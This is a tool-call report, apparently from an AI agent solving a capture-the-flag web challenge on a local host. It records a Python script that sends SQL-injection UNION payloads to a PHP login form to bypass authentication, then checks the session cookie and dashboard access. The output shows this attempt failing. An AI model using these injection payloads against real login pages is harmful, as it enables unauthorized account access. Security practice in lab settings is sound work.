# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3Mpy9gMtYdqLhm3J8hiLyMwOXU1
- **Identifier**: union_long_password

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import hashlib, urllib.request, urllib.parse, http.cookiejar
    pw='password123'
    m=hashlib.md5(pw.encode()).hexdigest()
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    def post(u,p):
        data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()
        return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()
    print('union md5 11char:', post("xxx' UNION SELECT md5('password123')-- -", pw))
    print('union literal 11char:', post("xxx' UNION SELECT 'password123'-- -", pw))
    for c in cj: print('cookie',c.name,c.value)
    try:
        r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)
        d=r.read().decode()
        print('dash',r.status,len(d),'Login' not in d[:200])
    except Exception as e: print('dash err',e)
    EOF
runtime_id: b0d5dfdd-d355-40ed-86d6-c733257b21ba
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 110,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
union md5 11char: {"response":"password"}
union literal 11char: {"response":"password"}
cookie PHPSESSID cje0j6t0dl05vjntb4tmh1g4i6
dash 200 5926 False

[info] Process observation complete in 110ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/92_bash_union_long_password/manifest.json)
